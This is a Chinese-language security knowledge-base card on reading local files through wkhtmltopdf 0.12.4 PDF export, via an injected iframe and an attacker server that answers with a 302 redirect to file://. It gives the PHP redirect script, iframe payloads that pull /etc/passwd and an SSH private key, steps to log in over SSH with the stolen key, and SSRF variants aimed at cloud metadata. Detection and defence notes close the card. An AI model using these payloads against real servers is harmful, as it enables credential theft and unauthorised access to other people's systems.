---
id: web-generic-ssrf-wkhtmltopdf-iframe-302-redirect-file-protocol-local-file-read
title: wkhtmltopdf PDF 导出 HTML 注入：iframe 指向攻击者 302 重定向到 file://，渲染器把 /etc/passwd 与 ~/.ssh/id_rsa 读进 PDF
type: scenario
domain: web
path: web/generic/ssrf
technique: wkhtmltopdf-iframe-http-redirect-to-file-local-file-read
tags:
- php
- pdf
- wkhtmltopdf
- ssrf
- file-read
- redirect
- file-protocol
- html-injection
- xss
- ssh-key
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1418
  verified_at: '2026-12-20T10:34:04+08:00'
  notes: 已对照原文与 PDF 截图核对：导出 PDF 元数据 /Creator (wkhtmltopdf 0.12.4)，iframe 指向攻击者 1.php 返回 302 Location:file:// 读出 /etc/passwd 与 RSA 私钥截图为证；与既有 --enable-local-file-access 内联 JS XHR 卡触发条件/PoC 不同，属独立变体；未独立复现。
url: /docs/web/generic/ssrf/web-generic-ssrf-wkhtmltopdf-iframe-302-redirect-file-protocol-local-file-read/
draft: false
kb_aliases:
- wkhtmltopdf 任意文件读取
- wkhtmltoimage SSRF 读本地文件
- 302 重定向 file 协议读文件
- PDF 导出 SSRF 读文件
- iframe 302 file://
- PDF 渲染器读 SSH 私钥
---

## 一句话结论

应用把用户可控的个人资料字段（如显示名）拼进 HTML 交给 `wkhtmltopdf` 导出 PDF 时，在字段里插入 `<iframe src="http://attacker/1.php?file=/etc/passwd">`，攻击者服务器返回 `302 Location: file:///etc/passwd`——wkhtmltopdf 0.12.4 会跟随这个 HTTP→file 的重定向、把本地文件内容渲染进 PDF（GitHub issue #3570 所述的 wkhtmltoimage SSRF/文件读取缺陷），于是攻击者可从导出的 PDF 里读到 `/etc/passwd` 与 `/home/<user>/.ssh/id_rsa`，再用私钥 SSH 登录。

## 原理

- **PDF 渲染器在服务端加载攻击者 HTML**：`export.php` 把用户资料生成 HTML 后调用 wkhtmltopdf 转 PDF；导出的 PDF 元数据里可见 `/Creator (wkhtmltopdf 0.12.4)`（可用它确认渲染器与版本）。用户字段未做 HTML 清洗——先注入 `<script>alert(1)</script>` 可见存储型 XSS。
- **iframe 触发服务端请求（SSRF）**：wkhtmltopdf 用 Qt WebKit 渲染，遇到 `<iframe src="...">` 会由渲染进程主动发起请求，并从攻击者控制的 HTTP 服务器取内容再画进 PDF。
- **HTTP 302 → file:// 协议切换**：旧版 wkhtmltopdf/wkhtmltoimage 跟随重定向时不对目标协议做白名单，`Location: file:///etc/passwd` 会被继续加载（wkhtmltopdf issue #3570：302 redirect to local file）。攻击者只需一个重定向脚本：
  ```php
  <?php
      $file = $_GET['file'];
      header("location:file://$file");
  ```
  就得到一个“HTTP URL 形式”的本地文件读取器；iframe 的 src 是 http，绕过了只检查初始 URL 的防护。
- **读到的内容进入 PDF**：渲染结果随 PDF 返回给攻击者；`/etc/passwd` 提供用户名，`~/.ssh/id_rsa` 提供私钥，可直接登录该低权限账号。
- **双重危害**：`<iframe src="http://内网地址">` 同时是 SSRF（内网探测/访问云元数据）；`<img>`、`<link>` 等资源标签同理。

## 触发条件

- 应用提供“导出 PDF/打印”等 HTML→PDF 功能，渲染引擎为旧版 wkhtmltopdf（Qt WebKit，如 0.12.4），且会跟随 302 重定向加载 `file://`。
- 用户可控字段被原样拼进待渲染 HTML（未转义 `<`、`>`），且该字段出现在导出的 PDF 页面中。
- 渲染进程（服务端）可出站访问攻击者的 HTTP 服务器（用于下发 302）。
- 渲染进程的系统用户对目标文件可读（`/etc/passwd`、用户家目录 `.ssh/id_rsa`）。
- 生成的 PDF 可回传/下载给攻击者。

## 利用步骤

1. 登录普通功能，编辑个人资料；在“显示名/姓名”等会出现在 PDF 里的字段填 `<script>alert(1)</script>`，导出 PDF 验证 HTML 未转义。
2. 下载 PDF，用 `strings` 或文本编辑器查看头部，看到 `/Creator (wkhtmltopdf 0.12.4)`，确认渲染器与版本。
3. 在 VPS 上放重定向脚本 `1.php`：`<?php $file=$_GET['file']; header("location:file://$file");`。
4. 把字段改为 `<iframe src="http://attacker/1.php?file=/etc/passwd" width="100%" height=1220></iframe>`，重新导出 PDF，在 PDF 中读到 `/etc/passwd`，得到系统用户名。
5. 同法读 `/home/<user>/.ssh/id_rsa`，PDF 中出现 RSA 私钥，保存后 `ssh -i id_rsa <user>@target` 获得 shell（原文以此获得低权限 shell）。
6. 之后可按常规做本地提权（SUID/服务权限等）。

## PoC

攻击者服务器上的重定向脚本（原文）：

```php
<?php
    $file = $_GET['file'];
    header("location:file://$file");
```

写入用户字段的 iframe 载荷（原文）：

```html
<iframe src="http://192.168.75.131/1.php?file=/etc/passwd" width="100%" height=1220></iframe>
```

读取私钥：

```html
<iframe src="http://192.168.75.131/1.php?file=/home/<user>/.ssh/id_rsa" width="100%" height=1220></iframe>
```

导出的 PDF 元数据（原文截图）：

```text
%PDF-1.4
1 0 obj
<<
/Title (Profile of admin)
/Creator (wkhtmltopdf 0.12.4)
/Producer (Qt 4.8.7)
```

PDF 中直接渲染出 `/etc/passwd` 全文和 `-----BEGIN RSA PRIVATE KEY-----` 私钥块（原文截图）。

## 变体与关联

- 关联 [[web-generic-xss-wkhtmltopdf-local-file-read-shadow-login]]：wkhtmltopdf 本地文件读取的另一种路径——需要服务端开启 `--enable-local-file-access`，用内联 JS 的同步 XHR 直接读 `file://`；本卡不依赖该开关，靠攻击者 302 重定向切换协议，payload 是 iframe 而不是 JS XHR，触发条件与 PoC 不同。
- 关联 [[web-generic-ssrf-html-to-pdf-online-converter-iframe-file-svg-onload]]（在线 HTML→PDF 服务 `<iframe src="file:///etc/passwd">` 直读未成功，属未验证的原语尝试）、[[web-generic-xss-pdf-renderer-option-injection-enable-local-file-access]]（借参数/选项注入打开 local file access）。
- 同类“文档转换器读本地文件”：[[web-generic-ssrf-pd4ml-attachment-file-read-dynamodb-poison]]、[[web-generic-ssrf-weasyprint-attachment-file-read]]、[[web-php-file-inclusion-mpdf-annotation-tag-embed-local-file]]。
- 变体：`<iframe src="http://169.254.169.254/latest/meta-data/">`、`<img src="http://内网/">` 走 SSRF；重定向也可指向 `file:///proc/self/environ`、源码、配置等；若 iframe 被禁可用 `<embed>`、`<object>`、`<img>`（图片仅能确认读取存在）。
- 边界：升级 wkhtmltopdf / 屏蔽重定向到 file 协议、禁用本地文件访问与 JS、HTML 转义、渲染器以低权限无敏感文件访问权的用户/容器运行、禁止出站访问，均可阻断。

## 检测与防御

- 检测：用户字段出现 `<iframe`、`<script`、`<embed`、`file://`、外链 http 地址；渲染进程对攻击者 IP 的出站请求；导出的 PDF 含 `root:x:0:0`、`BEGIN RSA PRIVATE KEY` 等本地文件特征；PDF 元数据暴露 wkhtmltopdf 版本。
- 防御：对进入 PDF 模板的用户字段做 HTML 转义（`htmlspecialchars`）或文本化；禁用不可信 HTML 渲染（禁止 JS 与 iframe/object/embed）；升级 wkhtmltopdf 到修复版本或改用不跟随跨协议重定向的渲染器；渲染进程跑在沙箱/低权限容器，不挂载 SSH 私钥等敏感文件；限制渲染进程出站网络。
